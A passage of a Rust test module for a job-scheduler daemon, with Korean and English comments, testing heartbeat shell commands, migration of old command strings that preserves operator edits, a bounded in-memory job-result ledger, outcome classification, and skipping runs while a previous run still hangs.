            cmd.contains(r#"c="$("$pk/bin/cys-dept" cwd "$d" 2>/dev/null)" || c="""#),
            "부서 cwd 를 조회하지 않는다: {cmd}"
        );
        assert!(
            cmd.contains(r#"ensure --socket "$s" ${c:+--cwd "$c"}"#),
            "조회한 cwd 를 ensure 에 넘기지 않는다(또는 빈 값에서 --cwd 를 생략하지 않는다): {cmd}"
        );
        // 팩 쪽 두 계약이 실재해야 이 잡이 성립한다(소스 대조 — 팩은 다른 레인 소유다).
        let dept = include_str!("../../../cysjavis-pack/bin/cys-dept");
        assert!(dept.contains("\n  cwd)"), "cys-dept 에 cwd 동사가 없다");
        let form = include_str!("../../../cysjavis-pack/bin/javis_formation.py");
        assert!(form.contains(r#"if a == "--cwd""#), "javis_formation 이 --cwd 를 읽지 않는다");
    }

    /// ★WP6-5 — ensure 실패를 누적하되 뒤 부서도 실행한다 · (성찰 2회) 실패 부서를 stderr 로 지목한다.
    /// 실패 방향: 중간 부서 실패를 마지막 부서 성공으로 가리면 schedule.error가 사라진다 · 부서명이
    /// 없으면 `rc=1` 만 남아 어느 부서를 봐야 하는지 모른다 · 성공 부서가 지목되면 오진이다.
    #[test]
    fn formation_heartbeat_surfaces_a_failing_ensure() {
        let cmd = builtin("formation-heartbeat")["command"].as_str().unwrap().to_string();
        assert!(!cmd.contains(concat!("--json ||", " true")), "ensure 실패를 삼킨다: {cmd}");
        assert!(
            cmd.contains(r#"--json || { rc=1; echo "formation-heartbeat: ensure failed dept=$d" >&2; }"#),
            "부서별 실패를 누적하지 않거나 실패 부서를 stderr 로 지목하지 않는다: {cmd}"
        );
        assert!(cmd.contains("rc=0;") && cmd.trim_end().ends_with("exit $rc"),
                "누적한 rc를 반환하지 않는다: {cmd}");
        let form = include_str!("../../../cysjavis-pack/bin/javis_formation.py");
        assert!(form.contains(r#"return 1 if state_kind(state) == "failed" else 0"#),
                "failed 외의 비0은 평시 심박 소음이다");

        // 실제 POSIX 셸로 중간 실패·후속 성공과 전부 성공을 잰다. 자식은 임시 스텁뿐이다.
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let root = std::env::temp_dir().join(format!(
                "cys-heartbeat-{}-{}", std::process::id(), now_epoch().to_bits()
            ));
            let bin = root.join("bin");
            std::fs::create_dir_all(&bin).unwrap();
            std::fs::write(bin.join("cys-dept"), r#"#!/bin/sh
case "$1" in
    list) printf 'first\nlast\n' ;;
    sock) printf '/tmp/%s.sock\n' "$2" ;;
    cwd) printf '/tmp/department %s\n' "$2" ;;
    *) exit 1 ;;
esac
"#).unwrap();
            std::fs::write(bin.join("python3"), r#"#!/bin/sh
printf '%s\n' "$4" >> "$CYS_PACK_DIR/seen"
if [ "$4" = /tmp/first.sock ] && [ "$FAIL_FIRST" = 1 ]; then
    printf 'ensure failed\n' >&2
    exit 1
fi
exit 0
"#).unwrap();
            std::fs::write(bin.join("javis_formation.py"), "stub\n").unwrap();
            for name in ["cys-dept", "python3"] {
                std::fs::set_permissions(bin.join(name), std::fs::Permissions::from_mode(0o700)).unwrap();
            }
            for (fail_first, expected) in [("1", 1), ("0", 0)] {
                let out = std::process::Command::new("/bin/sh")
                    .arg("-c").arg(&cmd).env_clear()
                    .env("HOME", &root).env("CYS_PACK_DIR", &root)
                    .env("PATH", &bin).env("FAIL_FIRST", fail_first)
                    .output().unwrap();
                assert_eq!(out.status.code(), Some(expected), "중간 실패 누적/성공 반환이 틀렸다");
                assert_eq!(std::fs::read_to_string(root.join("seen")).unwrap(),
                           "/tmp/first.sock\n/tmp/last.sock\n", "실패 뒤 부서가 실행되지 않았다");
                let stderr = String::from_utf8_lossy(&out.stderr);
                assert_eq!(stderr.contains("ensure failed"), expected == 1);
                // (성찰 2회) 실패 부서 지목 — first 만, last 는 아니다.
                assert_eq!(
                    stderr.contains("formation-heartbeat: ensure failed dept=first"), expected == 1,
                    "실패 부서 지목이 틀렸다(FAIL_FIRST={fail_first}): {stderr}"
                );
                assert!(!stderr.contains("dept=last"), "성공한 부서가 실패로 지목됐다: {stderr}");
                std::fs::remove_file(root.join("seen")).unwrap();
            }
            std::fs::remove_dir_all(root).unwrap();
        }
    }

    /// ★WP6-5 — 동버전 기존 설치본의 이번 구 표현을 이관하고 운영자 편집은 보존한다.
    #[test]
    fn heartbeat_fix_reaches_existing_installs_via_the_migration_table() {
        let old = BUILTIN_COMMAND_MIGRATIONS.iter()
            .find(|(id, old, _)| *id == "formation-heartbeat"
                && old.contains("--cwd") && old.contains(concat!("--json ||", " true")))
            .expect("현재 구 표현이 이관표에 없다 — P3 구 표현만으로는 기존 설치본에 안 닿는다");
        let want = builtin("formation-heartbeat");
        let mut existing = want.clone();
        existing["command"] = json!(old.1);
        existing["every_minutes"] = json!(17);
        let mut jobs = vec![existing.clone()];
        let (changed, conflicts, _) = apply_builtin_jobs(&mut jobs);
        assert!(changed && conflicts.is_empty());
        assert_eq!(jobs[0]["command"], want["command"]);
        assert!(jobs[0]["command"].as_str().unwrap().contains("exit $rc"));
        // (성찰 2회) 이관 결과에 실패 부서 지목이 실려 있다.
        assert!(
            jobs[0]["command"].as_str().unwrap().contains("ensure failed dept=$d"),
            "이관 뒤 실패 부서 지목이 없다"
        );
        assert_eq!(jobs[0]["every_minutes"], 17, "command 외의 운영자 편집이 소실됐다");
        existing["command"] = json!(format!("{} # 운영자 주석", old.1));
        let mut edited = vec![existing.clone()];
        let _ = apply_builtin_jobs(&mut edited);
        assert_eq!(edited[0], existing, "구 표현과 다른 운영자 편집이 소실됐다");
        assert_eq!(BUILTIN_JOBS_VERSION, 2, "표적 이관에 전역 버전을 올렸다(§B-5 위반)");
    }

    /// ★U10(0.14.41) 0.14.40 설치본이 심은 편성 심박 command — **바이트 정확 사본**(이관표 대조용).
    const U10_PRE_HEARTBEAT: &str = "pk=\"${CYS_PACK_DIR:-$HOME/.cys/pack}\"; [ -x \"$pk/bin/cys-dept\" ] || exit 0; [ -f \"$pk/bin/javis_formation.py\" ] || exit 0; rc=0; for d in $(\"$pk/bin/cys-dept\" list 2>/dev/null); do s=\"$(\"$pk/bin/cys-dept\" sock \"$d\" 2>/dev/null)\" || continue; [ -n \"$s\" ] || continue; c=\"$(\"$pk/bin/cys-dept\" cwd \"$d\" 2>/dev/null)\" || c=\"\"; python3 \"$pk/bin/javis_formation.py\" ensure --socket \"$s\" ${c:+--cwd \"$c\"} --json || { rc=1; echo \"formation-heartbeat: ensure failed dept=$d\" >&2; }; done; exit $rc";

    /// ★U10(0.14.41 · 반박 M1/DD1) 편성 심박은 부서마다 **그 부서 팩**(cys-dept `dept_pack` 과 같은 규칙)으로
    /// 편성을 돌린다 — 본부 팩 env 로 돌면 새로 띄운 부서 좌석에 본부 지침·MEMORY 가 주입되고 각성 훅 경고가
    /// 켤 때마다 오탐으로 쌓인다. 부서 팩이 설치 전(boot_node 부재)이면 종전 팩(`$pk`)으로 접는다(자가치유
    /// 전멸 방지 — 편성 실패로 번지지 않는다). CYS_STATE_DIR 는 건드리지 않는다(싱글플라이트 락 불변식).
    #[test]
    fn u10_formation_heartbeat_runs_each_dept_in_its_lane_pack() {
        let cmd = builtin("formation-heartbeat")["command"].as_str().unwrap().to_string();
        assert!(
            cmd.contains(r#"lp="$HOME/.cys/pack-dept-$d"; { [ -f "$lp/bin/javis_boot_node.py" ] && [ ! -e "$pk/AUTOPILOT_PAUSED" ]; } || lp="$pk";"#),
            "부서 레인 팩 유도(+설치 전·본부 kill-switch 폴백)가 없다: {cmd}"
        );
        assert!(
            cmd.contains(r#"CYS_PACK_DIR="$lp" python3 "$pk/bin/javis_formation.py" ensure --socket "$s""#),
            "편성에 레인 팩을 싣지 않는다: {cmd}"
        );
        assert!(!cmd.contains("CYS_STATE_DIR"), "편성 락 불변식 위반 — CYS_STATE_DIR 를 재설정했다: {cmd}");
        let dept = include_str!("../../../cysjavis-pack/bin/cys-dept");
        assert!(
            dept.contains(r#"dept_pack(){ echo "$HOME/.cys/pack-dept-$1"; }"#),
            "cys-dept 의 부서 팩 규칙과 심박 규칙이 갈렸다"
        );
        assert!(
            BUILTIN_COMMAND_MIGRATIONS
                .iter()
                .any(|(id, old, _)| *id == "formation-heartbeat" && *old == U10_PRE_HEARTBEAT),
            "0.14.40 설치본의 심박이 이관표에 없다 — 기존 함대에 닿지 않는다"
        );
        let mut jobs = vec![{
            let mut j = builtin("formation-heartbeat");
            j["command"] = json!(U10_PRE_HEARTBEAT);
            j
        }];
        let (changed, conflicts, _) = apply_builtin_jobs(&mut jobs);
        assert!(changed && conflicts.is_empty(), "0.14.40 심박이 이관되지 않았다");
        assert_eq!(jobs[0]["command"].as_str(), Some(cmd.as_str()));

        // 실제 POSIX 셸: 부서 팩 설치됨 → 그 팩 · 미설치 → $pk · CYS_STATE_DIR 통과.
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let root = std::env::temp_dir().join(format!(
                "cys-u10-hb-{}-{}", std::process::id(), now_epoch().to_bits()
            ));
            let bin = root.join("bin");
            std::fs::create_dir_all(&bin).unwrap();
            std::fs::create_dir_all(root.join(".cys/pack-dept-first/bin")).unwrap();
            std::fs::write(root.join(".cys/pack-dept-first/bin/javis_boot_node.py"), "stub\n").unwrap();
            std::fs::write(bin.join("cys-dept"), r#"#!/bin/sh
case "$1" in
    list) printf 'first\nlast\n' ;;
    sock) printf '/tmp/%s.sock\n' "$2" ;;
    cwd) exit 4 ;;
    *) exit 1 ;;
esac
"#).unwrap();
            std::fs::write(bin.join("python3"), r#"#!/bin/sh
printf '%s %s %s\n' "$4" "$CYS_PACK_DIR" "${CYS_STATE_DIR:-unset}" >> "$HOME/seen"
exit 0
"#).unwrap();
            std::fs::write(bin.join("javis_formation.py"), "stub\n").unwrap();
            for name in ["cys-dept", "python3"] {
                std::fs::set_permissions(bin.join(name), std::fs::Permissions::from_mode(0o700)).unwrap();
            }
            let out = std::process::Command::new("/bin/sh")
                .arg("-c").arg(&cmd).env_clear()
                .env("HOME", &root).env("CYS_PACK_DIR", &root)
                .env("CYS_STATE_DIR", "/tmp/u10-state")
                .env("PATH", &bin)
                .output().unwrap();
            assert_eq!(out.status.code(), Some(0), "{}", String::from_utf8_lossy(&out.stderr));
            let seen = std::fs::read_to_string(root.join("seen")).unwrap();
            assert_eq!(
                seen,
                format!(
                    "/tmp/first.sock {}/.cys/pack-dept-first /tmp/u10-state\n/tmp/last.sock {} /tmp/u10-state\n",
                    root.display(),
                    root.display()
                ),
                "부서 레인 팩 선택 또는 미설치 폴백이 틀렸다"
            );
            // 본부 팩 kill-switch 파일 → 부서 팩으로 전환하지 않는다(종전 정지 범위 유지).
            std::fs::remove_file(root.join("seen")).unwrap();
            std::fs::write(root.join("AUTOPILOT_PAUSED"), "").unwrap();
            let out = std::process::Command::new("/bin/sh")
                .arg("-c").arg(&cmd).env_clear()
                .env("HOME", &root).env("CYS_PACK_DIR", &root)
                .env("PATH", &bin)
                .output().unwrap();
            assert_eq!(out.status.code(), Some(0));
            let seen = std::fs::read_to_string(root.join("seen")).unwrap();
            assert!(
                seen.lines().all(|l| l.split(' ').nth(1) == Some(root.to_str().unwrap())),
                "본부 kill-switch 중인데 부서 팩으로 전환했다(정지 우회): {seen}"
            );
            std::fs::remove_dir_all(root).unwrap();
        }
    }

    /// ★P8 — 승격 틱은 **좌석 신원 전부**를 지운 role-less 집행자로 돈다.
    ///
    /// 실패 방향: `CYS_ROLE` 만 지우면 `CYS_SURFACE_ID` 를 물려받은 cysd 가 자기를 'master' 로
    /// 권위 있게 답하고, cys-dept 단일소유 가드가 승격을 **exit 7 로 거부**한다 — 10분마다,
    /// 조용히, 영구히(대기형 CEO 가 영원히 승격되지 않는다).
    #[test]
    fn p8_promote_tick_scrubs_every_seat_identity_input() {
        let cmd = builtin("ceo-promote-pending-tick")["command"].as_str().unwrap().to_string();
        for k in [
            "CYS_ROLE",
            "CYS_SURFACE_ID",
            "CYS_SURFACE_REF",
            "CYS_SEAT_TOKEN",
            "CYS_DEPT_ROTATE",
        ] {
            assert!(
                cmd.contains(&format!("-u {k}")),
                "좌석 신원 입력 '{k}' 를 지우지 않는다 — 그 하나로 판정이 뚫린다: {cmd}"
            );
        }
    }

    /// ★이관 — 두 수정이 **기존 설치본**에 닿는다(동버전 무접촉 계약을 깨지 않고).
    ///
    /// 실패 방향(이 검체가 없을 때): builtin 의 command 만 고치면 `_builtin_version` 이 같아
    /// `apply_builtin_jobs` 가 무접촉하고, 결함 있는 구 표현이 실제 함대에 영원히 남는다
    /// (신규 설치에서만 고쳐진다 = 피해자에게 닿지 않는 수정).
    #[test]
    fn migration_upgrades_the_known_bad_command_but_never_an_operator_edit() {
        // ① 표의 구 표현은 실제로 **지금 코드 정의와 다르다**(표가 죽은 항목이 아니다).
        for (id, old, why) in BUILTIN_COMMAND_MIGRATIONS {
            let want = builtin(id)["command"].as_str().unwrap().to_string();
            assert_ne!(
                &want, old,
                "이관표의 '{id}' 구 표현이 코드 정의와 같다 — 표가 무의미하다(또는 수정이 사라졌다)"
            );
            // (성찰 2회) 항목마다 자기 사유가 있다 — 이관 로그가 남의 결함을 찍지 않는다.
            assert!(!why.trim().is_empty(), "이관표 '{id}' 항목에 사유가 없다");
        }
        // ② 구 표현 = 이관된다(동버전인데도).
        let ver = builtin("formation-heartbeat")["_builtin_version"].as_u64().unwrap();
        let mut jobs = vec![serde_json::json!({
            "id": "formation-heartbeat",
            "every_minutes": 10,
            "action": "command",
            "base_only": true,
            "command": BUILTIN_COMMAND_MIGRATIONS[0].1,
            "_builtin": "formation",
            "_builtin_version": ver
        })];
        let (changed, conflicts, _) = apply_builtin_jobs(&mut jobs);
        assert!(changed, "구 표현이 이관되지 않았다");
        assert!(conflicts.is_empty(), "우리 잡이 선점 충돌로 보고됐다: {conflicts:?}");
        let migrated = jobs
            .iter()
            .find(|j| j["id"].as_str() == Some("formation-heartbeat"))
            .unwrap()["command"]
            .as_str()
            .unwrap()
            .to_string();
        assert!(migrated.contains("--cwd"), "이관 뒤에도 --cwd 가 없다: {migrated}");

        // ③ 음성 대조 — **운영자 편집은 건드리지 않는다**(구 표현과 한 글자만 달라도).
        let edited = format!("{} # 운영자 주석", BUILTIN_COMMAND_MIGRATIONS[0].1);
        let mut jobs2 = vec![serde_json::json!({
            "id": "formation-heartbeat",
            "every_minutes": 10,
            "action": "command",
            "base_only": true,
            "command": edited.clone(),
            "_builtin": "formation",
            "_builtin_version": ver
        })];
        let _ = apply_builtin_jobs(&mut jobs2);
        assert_eq!(
            jobs2
                .iter()
                .find(|j| j["id"].as_str() == Some("formation-heartbeat"))
                .unwrap()["command"]
                .as_str()
                .unwrap(),
            edited,
            "운영자 수기 편집이 무언 소실됐다(§B-5 위반)"
        );

        // ④ 전역 버전은 이 이관으로 올라가지 않는다(범프 = 모든 builtin 통째 교체).
        assert_eq!(BUILTIN_JOBS_VERSION, 2, "표적 이관에 전역 버전을 올렸다(§B-5 위반)");
    }
}

/// ★U4-B2①(0.14.41) 스케줄 잡 결과 원장 검체 — 메모리 전용 · 드러내기만.
#[cfg(test)]
mod b2_job_results {
    use super::tests::test_daemon;
    use super::*;
    use std::sync::atomic::{AtomicU64, Ordering};

    // ───────── U4-B2① 스케줄 잡 결과 원장(메모리 전용 · 드러내기만) ─────────

    fn b2_unique(tag: &str) -> String {
        static SEQ: AtomicU64 = AtomicU64::new(0);
        format!(
            "b2-{tag}-{}-{}",
            std::process::id(),
            SEQ.fetch_add(1, Ordering::Relaxed)
        )
    }

    fn job(time: Option<&str>, days: &[&str]) -> Job {
        Job {
            id: "t".into(),
            time: time.map(|s| s.to_string()),
            every_minutes: None,
            align: false,
            at: None,
            close_after_secs: None,
            days: days.iter().map(|s| s.to_string()).collect(),
            action: "push".into(),
            to: None,
            text: None,
            text_command: None,
            command: None,
            if_absent: None,
            fresh: false,
            base_only: false,
            via_queue: false,
            launch: None,
        }
    }

    fn b2_cmd_job(id: &str, cmd: &str) -> Job {
        let mut j = job(None, &[]);
        j.id = id.into();
        j.action = "command".into();
        j.command = Some(cmd.into());
        j
    }

    /// ★U4-B2① 핀: 주기 잡이 매번 실패해도 `schedule list` 에는 '제때 발화'만 보였다
    /// (`last_fired` 는 발화 **전** 기록 · 결과 필드 0). 결과 원장이 `status()`(= `schedule.status`
    /// RPC = `cys schedule list`)로 드러나야 한다 — 실패 연속 계수 · 성공 재설정 · skip 구분.
    /// ★개정 전 소스에서는 적색이다(`job_results` 키 부재).
    #[tokio::test(flavor = "current_thread")]
    async fn schedule_job_results_expose_failure_streak_and_reset() {
        let daemon = test_daemon();
        let id = b2_unique("fail");
        for _ in 0..3 {
            fire(Arc::clone(&daemon), b2_cmd_job(&id, "exit 3")).await;
        }
        let st = status(&daemon);
        let r = &st["job_results"][id.as_str()];
        assert_eq!(r["last_result"].as_str(), Some("error"), "{st}");
        assert_eq!(r["consecutive_failures"].as_u64(), Some(3), "{r}");
        assert_eq!(r["consecutive_non_ok"].as_u64(), Some(3), "{r}");
        assert!(r["last_ok_at"].is_null(), "성공한 적이 없으면 null 이다(0 으로 위장 금지): {r}");
        assert!(r["last_result_at"].as_i64().is_some(), "{r}");
        assert!(
            r["last_detail"].as_str().unwrap_or("").contains('3'),
            "실패 사유(종료코드)가 남아야 한다: {r}"
        );
        // 성공 1회 → 두 연속 계수 재설정 + last_ok_at 기록(재무장).
        fire(Arc::clone(&daemon), b2_cmd_job(&id, "exit 0")).await;
        let st = status(&daemon);
        let r = &st["job_results"][id.as_str()];
        assert_eq!(r["last_result"].as_str(), Some("ok"), "{r}");
        assert_eq!(r["consecutive_failures"].as_u64(), Some(0), "{r}");
        assert_eq!(r["consecutive_non_ok"].as_u64(), Some(0), "{r}");
        assert!(r["last_ok_at"].as_i64().is_some(), "{r}");
        // skip(대상 역할 부재 · if_absent=skip)은 실패가 아니지만 ok 도 아니다(D2 — 거짓 OK 금지).
        let sid = b2_unique("skip");
        let mut p = job(None, &[]);
        p.id = sid.clone();
        p.to = Some("b2-nobody".into());
        p.text = Some("[b2] x".into());
        p.if_absent = Some("skip".into());
        for _ in 0..2 {
            fire(Arc::clone(&daemon), p.clone()).await;
        }
        let st = status(&daemon);
        let r = &st["job_results"][sid.as_str()];
        assert_eq!(r["last_result"].as_str(), Some("skipped"), "{r}");
        assert_eq!(r["consecutive_non_ok"].as_u64(), Some(2), "{r}");
        assert_eq!(r["consecutive_failures"].as_u64(), Some(0), "skip 은 실패로 세지 않는다: {r}");
        assert!(r["last_ok_at"].is_null(), "{r}");
    }

    /// ★U4-B2① 핀: 결과 5분류 — `Ok` 팔이라도 적재(queued)·건너뜀(skipped)은 성공(ok)이 아니다
    /// (반박 D2), 시간초과(timeout)는 오류(error)와 따로 센다(반박 D11 — formation 600s 오보 구분).
    #[test]
    fn classify_fire_result_five_kinds() {
        use JobResultKind as K;
        let ok = |s: &str| classify_fire_result(&Ok(s.to_string()));
        let err = |s: &str| classify_fire_result(&Err(s.to_string()));
        assert_eq!(ok("command exit=Some(0)"), K::Ok);
        assert_eq!(ok("pushed to master (surface:3)"), K::Ok);
        assert_eq!(ok("fresh-launched and pushed (surface:9)"), K::Ok);
        assert_eq!(ok("queued to cso (surface:4)"), K::Queued);
        assert_eq!(ok("fresh-launched and queued (surface:9)"), K::Queued);
        // ★review1 m7 FIX: WP-B4가 deliver_push에 도입 예정인 모달 우회 문안(별도 워크트리
        // wp41-B4) — 공백 없이 "queued("로 이어진다. 좁은 "queued " 접두라면 여기서 Ok(성공)로
        // 새어 CSO가 오독한다(통합 전 이 워크트리에서 선제 회귀 핀).
        assert_eq!(ok("queued(modal) to cso (surface:4)"), K::Queued, "WP-B4 통합 대비 — queued(modal) 도 큐 적재다");
        assert_eq!(ok("skipped: role 'cso' absent (if_absent=skip)"), K::Skipped);
        assert_eq!(err("command timed out (600s)"), K::Timeout);
        assert_eq!(err("launch-agent timed out (180s)"), K::Timeout);
        assert_eq!(err("text_command 30초 타임아웃"), K::Timeout);
        assert_eq!(err("command 비정상 종료(Some(3)): boom"), K::Error);
        // 명령 자신의 stderr 에 섞인 "timed out" 은 상한 만료가 아니다.
        assert_eq!(err("command 비정상 종료(Some(28)): curl: (28) Operation timed out"), K::Error);
        assert_eq!(err("role 'x' absent (set if_absent=launch|skip)"), K::Error);
    }

    /// ★U4-B2① 소스 핀: 분류기가 읽는 문안은 **생산자의 문안 그대로**여야 한다 — 한쪽만 바뀌면
    /// 적재가 성공으로(또는 시간초과가 오류로) 조용히 접힌다.
    #[test]
    fn classify_fire_result_matches_producer_wording() {
        let src = include_str!("schedule.rs");
        for needle in [
            "format!(\"skipped: role '{to}' absent (if_absent=skip)\")",
            "format!(\"{how} to {to} (surface:{sid})\")",
            "format!(\"fresh-launched and {how} (surface:{sid})\")",
            ".map(|_| \"queued\")",
            "d.starts_with(\"queued\")",
            "return Ok(\"pushed\");",
            "\"command timed out (600s)\"",
            "\"launch-agent timed out (180s)\"",
            "\"text_command 30초 타임아웃\"",
        ] {
            assert!(src.contains(needle), "생산자 문안이 바뀌었다 — 분류기와 함께 고쳐라: {needle}");
        }
    }

    /// ★U4-B2① 핀: 원장은 **상한이 있고**(오래된 항목부터 밀려남) 사유 문안은 절단된다.
    #[test]
    fn job_result_ledger_is_bounded_and_truncates_detail() {
        let mut l = JobResultLedger::default();
        for i in 0..(JOB_RESULT_LEDGER_CAP + 10) {
            l.record(&format!("j{i}"), JobResultKind::Ok, "x", i as i64);
        }
        assert_eq!(l.len(), JOB_RESULT_LEDGER_CAP);
        assert!(l.get("j0").is_none(), "가장 오래된 항목부터 밀려나야 한다");
        assert!(l.get(&format!("j{}", JOB_RESULT_LEDGER_CAP + 9)).is_some());
        // 이미 있는 id 의 갱신은 밀어내기를 일으키지 않는다.
        let keep = format!("j{}", JOB_RESULT_LEDGER_CAP + 9);
        l.record(&keep, JobResultKind::Error, &"가".repeat(1000), 10_000);
        assert_eq!(l.len(), JOB_RESULT_LEDGER_CAP);
        let e = l.get(&keep).unwrap();
        assert_eq!(e.last_detail.chars().count(), JOB_RESULT_DETAIL_MAX_CHARS);
        assert_eq!(e.consecutive_failures, 1);
        assert_eq!(e.last_ok_at, Some((JOB_RESULT_LEDGER_CAP + 9) as i64), "직전 성공 시각 보존");
    }

    /// ★U4-B2① 소스 핀(반박 D1·설계 §3 B2①): 원장은 **메모리 전용**이다 — `schedule_state.json`
    /// 에 두 번째 writer 가 생기면 고정 tmp 이름 경합으로 손상 격리→재시드 계급(앵커 ③)이 다시 열린다.
    /// 그리고 원장은 **발화 판정에 쓰이지 않는다**(드러내기만 — 발화 억제·지연 0).
    #[test]
    fn job_result_ledger_is_memory_only_and_never_gates_firing() {
        let src = include_str!("schedule.rs");
        let at = src.find("impl JobResultLedger {").expect("원장 impl 소실");
        let end = at + src[at..].find("\n}\n").expect("impl 끝");
        let body = &src[at..end];
        assert!(
            !body.contains("std::fs") && !body.contains("save_state") && !body.contains("File::"),
            "결과 원장이 디스크에 쓴다 — 메모리 전용 계약 위반"
        );
        let st = src.find("struct ScheduleState {").expect("ScheduleState 소실");
        let st_end = st + src[st..].find("\n}\n").expect("struct 끝");
        let st_body = &src[st..st_end];
        assert!(
            !st_body.contains("job_result") && !st_body.contains("consecutive"),
            "영속 스키마에 결과 필드가 들어갔다(두 번째 writer 계급)"
        );
        for f in ["\nfn scheduler_tick(", "\nfn scheduler_tick_jobs("] {
            let t = src.find(f).expect("scheduler_tick 소실");
            let t_end = t + 1 + src[t + 1..].find("\n}\n").expect("tick 끝");
            assert!(
                !src[t..t_end].contains("job_result"),
                "발화 판정이 결과 원장을 읽는다 — 드러내기 전용 계약 위반(발화 억제 금지)"
            );
        }
    }

    // ───────── S.06: a command job is not started again while its own last run still goes ─────────

    /// A built-in job comes back at its next turn behind the deadline, whatever hangs; any other waits for its own run.
    #[test]
    fn s06_0_a_hanging_run_starves_no_built_in_job() {
        let secs = Duration::from_secs;
        for job in builtin_jobs().iter().filter(|j| j["action"] == "command") {
            let id = job["id"].as_str().unwrap();
            assert!(last_run_blocks(id, secs(569)), "{id}: a second run beside one that may still be well");
            assert!(!last_run_blocks(id, secs(570)), "{id}: starved by a run that hangs");
        }
        assert!(last_run_blocks("formation-heartbeat", secs(0)), "control: the list of built-in jobs was read");
        assert!(last_run_blocks("a-job-of-the-owner", secs(86_400)));
    }

    /// A job in a folder of its own: every run writes one line into `runs`; the shell's `rest` decides how long it goes.
    #[cfg(unix)]
    fn s06_job(tag: &str, rest: &str) -> (Job, PathBuf) {
        let id = b2_unique(tag);
        let dir = std::env::temp_dir().join(&id);
        std::fs::create_dir_all(&dir).unwrap();
        let job = b2_cmd_job(&id, &format!("cd '{}' && echo run >> runs && {rest}", dir.display()));
        (job, dir)
    }
    /// Goes until the test makes the file `go`; ends by itself after some 20 s, so that a failed test leaves nothing behind.
    #[cfg(unix)]
    const S06_WAITS: &str = "n=0; while [ ! -e go ] && [ $n -lt 400 ]; do sleep 0.05; n=$((n+1)); done";
    #[cfg(unix)]
    fn s06_runs(dir: &std::path::Path) -> usize {
        std::fs::read_to_string(dir.join("runs")).unwrap_or_default().lines().count()
    }
    /// One turn of the job, waited for as long as the test needs: a turn that is skipped is over at once.
    #[cfg(unix)]
    async fn s06_turn(daemon: &Arc<Daemon>, job: &Job, millis: u64) -> bool {
        tokio::time::timeout(Duration::from_millis(millis), fire(Arc::clone(daemon), job.clone())).await.is_ok()
    }
    /// Turns until the job has run `wanted` times (at most 10 s).
    #[cfg(unix)]
    async fn s06_until(daemon: &Arc<Daemon>, job: &Job, dir: &std::path::Path, wanted: usize) -> usize {
        for _ in 0..100 {
            if s06_runs(dir) >= wanted {
                break;
            }
            s06_turn(daemon, job, 100).await;
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        s06_runs(dir)
    }

    #[cfg(unix)]
    #[tokio::test(flavor = "current_thread")]
    async fn s06_1_a_job_whose_last_run_still_goes_is_not_started_again() {
        let daemon = test_daemon();
        let (job, dir) = s06_job("s06-1", S06_WAITS);
        let first = tokio::spawn(fire(Arc::clone(&daemon), job.clone()));
        for _ in 0..200 {
            if s06_runs(&dir) == 1 { break; }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        assert_eq!(s06_runs(&dir), 1, "control: the first run has begun");
        let over = s06_turn(&daemon, &job, 1500).await;
        let (runs, st) = (s06_runs(&dir), status(&daemon));
        std::fs::write(dir.join("go"), "").unwrap();
        first.await.unwrap();
        assert_eq!(runs, 1, "the job was started a second time while its last run still went");
        assert!(over, "a skipped turn is over at once");
        let r = &st["job_results"][job.id.as_str()];
        assert_eq!(r["last_result"], "skipped", "{r}");
        assert_eq!(r["consecutive_failures"], 0, "a skipped turn is no failure: {r}");
        assert!(r["last_detail"].as_str().unwrap().contains("still going"), "the reason: {r}");
        let st = status(&daemon);
        assert_eq!(st["job_results"][job.id.as_str()]["last_result"], "ok", "the run itself ended well: {st}");
        assert_eq!(s06_until(&daemon, &job, &dir, 2).await, 2, "a run that has ended blocks nobody");
    }

    /// 0156-FLOORDIP F3: a job that hangs is held back and SAID: once from 600 s on, then at every full day of that run.
    #[cfg(unix)]
    #[tokio::test(flavor = "current_thread")]
    async fn floordip_a_job_held_by_a_run_that_hangs_is_told_once_and_then_daily() {
        let daemon = test_daemon();
        let (job, dir) = s06_job("floordip", S06_WAITS);
        assert!(!s06_turn(&daemon, &job, 300).await, "control: the first run goes on");
        for _ in 0..500 {
            if s06_runs(&dir) == 1 { break; }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        let older = |secs: u64| {
            let mut runs = COMMAND_RUNS.lock().unwrap();
            let begun = &mut runs.iter_mut().find(|r| r.1 == job.id).unwrap().2;
            *begun = begun.checked_sub(Duration::from_secs(secs)).expect("a machine up for that long");
        };
        let told = || {
            let all = daemon.bus.replay_after(0);
            all.iter().filter(|e| e["name"] == "schedule.error" && e["payload"]["job_id"] == job.id.as_str()).count()
        };
        s06_turn(&daemon, &job, 1500).await;
        let young = told();
        older(601);
        s06_turn(&daemon, &job, 1500).await;
        let (first, st) = (told(), status(&daemon));
        s06_turn(&daemon, &job, 1500).await;
        let again = told();
        let runs = s06_runs(&dir);
        std::fs::write(dir.join("go"), "").unwrap();
        assert_eq!((young, first, again), (0, 1, 1), "nothing before 600 s, then once");
        let r = &st["job_results"][job.id.as_str()];
        assert_eq!(r["last_result"], "error", "{r}");
        assert!(r["last_detail"].as_str().unwrap().contains("still going"), "the reason: {r}");
        assert_eq!(runs, 1, "the holding itself stays");
        assert_eq!(s06_until(&daemon, &job, &dir, 2).await, 2, "a run that has ended blocks nobody");
    }

    /// The same by numbers: `told` is what the run has been told for already.
    #[test]
    fn floordip_a_hold_is_told_from_600_seconds_on_then_at_each_day_of_the_run() {
        let mut told = 0;
        let days: Vec<u64> = [30, 599, 600, 630, 86_399, 86_400, 86_430, 172_799, 172_800, 172_830]
            .into_iter().filter(|s| hold_is_told(Duration::from_secs(*s), &mut told)).collect();
        assert_eq!(days, [600, 86_400, 172_800]);
        let mut late = 0;
        assert!(hold_is_told(Duration::from_secs(400_000), &mut late), "first asked late: told");
        assert!(!hold_is_told(Duration::from_secs(400_030), &mut late), "and once only");
    }

    /// At its deadline the daemon stops waiting for a run and does not end it: it still goes, so it still counts.
    #[cfg(unix)]
    #[tokio::test(flavor = "current_thread")]
    async fn s06_2_a_run_nobody_waits_for_any_more_still_counts() {
        let daemon = test_daemon();
        let (job, dir) = s06_job("s06-2", S06_WAITS);
        assert!(!s06_turn(&daemon, &job, 300).await, "control: the first run goes on");
        for _ in 0..500 {
            if s06_runs(&dir) == 1 { break; }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        let before = s06_runs(&dir);
